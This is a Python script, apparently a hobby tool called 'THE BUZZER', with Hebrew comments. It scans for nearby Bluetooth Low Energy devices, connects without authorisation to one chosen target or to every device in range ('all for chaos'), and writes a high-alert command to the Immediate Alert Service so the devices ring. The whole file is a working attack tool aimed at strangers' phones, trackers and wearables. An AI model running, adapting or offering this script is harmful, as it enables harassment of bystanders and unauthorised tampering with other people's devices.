import asyncio
from bleak import BleakScanner, BleakClient
import os
import sys

# --- הגדרות התקיפה ---
IAS_SERVICE_UUID = "00001802-0000-1000-8000-00805f9b34fb"
ALERT_LEVEL_CHAR_UUID = "00002a06-0000-1000-8000-00805f9b34fb"
HIGH_ALERT = b'\x02' 

# --- צבעים ---
GREEN = '\033[92m'
RED = '\033[91m'
YELLOW = '\033[93m'
CYAN = '\033[96m'
BOLD = '\033[1m'
RESET = '\033[0m'
CLEAR = 'cls' if os.name == 'nt' else 'clear'

async def try_trigger_alarm(device):
    # תיקון: מחקנו את ה-RSSI מכאן כי הוא גרם לקריסה
    print(f"\n{YELLOW}[*] TARGETING: {device.name or device.address}{RESET}")
    print(f"{YELLOW}[*] Initiating Connection Protocol...{RESET}")
    
    try:
        async with BleakClient(device, timeout=6.0) as client:
            print(f"{GREEN}[+] Connected! Scanning for Vulnerable Services...{RESET}")
            
            services = client.services
            target_service = None
            
            for s in services:
                if str(s.uuid) == IAS_SERVICE_UUID:
                    target_service = s
                    break
            
            if target_service:
                print(f"{BOLD}{GREEN}[!!!] VULNERABILITY FOUND: Immediate Alert Service (IAS){RESET}")
                print(f"{RED}[*] SENDING HIGH ALERT COMMAND...{RESET}")
                
                await client.write_gatt_char(ALERT_LEVEL_CHAR_UUID, HIGH_ALERT, response=True)
                
                print(f"{BOLD}{CYAN}>>> PACKET SENT. IF SUPPORTED, DEVICE IS RINGING.{RESET}")
            else:
                print(f"{RED}[-] Target is secure. No Alert Service found.{RESET}")
                
    except Exception as e:
        # זה נורמלי להיכשל, רוב המכשירים יחסמו אותנו
        print(f"{RED}[!] CONNECTION REJECTED / FAILED.{RESET}")

async def main():
    os.system(CLEAR)
    print(f"{BOLD}{RED}===============================================")
    print(f"   📢   THE BUZZER: PROXIMITY ALERT SYSTEM")
    print(f"==============================================={RESET}")
    print(f"{YELLOW}[*] Scanning for potential targets...{RESET}")
    
    devices = await BleakScanner.discover(timeout=5.0, return_adv=True)
    sorted_items = sorted(devices.values(), key=lambda x: x[1].rssi, reverse=True)
    
    targets = []
    
    print(f"\n{CYAN}ID  | RSSI | NAME{RESET}")
    print("-" * 40)
    
    i = 0
    for device, adv in sorted_items:
        if adv.rssi < -95: continue
        name = device.name or "Unknown"
        print(f"{i:<3} | {adv.rssi:<4} | {name}")
        targets.append(device)
        i += 1
        
    print("-" * 40)
    print("WARNING: Attempts to trigger 'Immediate Alert'.")
    
    choice = input(f"\n{BOLD}Select Target ID (or 'all' for chaos): {RESET}")
    
    if choice.lower() == 'all':
        print(f"\n{RED}[!!!] LAUNCHING MASS WAKE-UP CALL...{RESET}")
        for t in targets:
            await try_trigger_alarm(t)
            # הפסקה קטנה בין תקיפות כדי לא להקריס את הבלוטות' במחשב שלך
            await asyncio.sleep(1)
            
    else:
        try:
            target_id = int(choice)
            if 0 <= target_id < len(targets):
                await try_trigger_alarm(targets[target_id])
            else:
                print("Invalid ID.")
        except:
            print("Invalid input.")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nAborted.")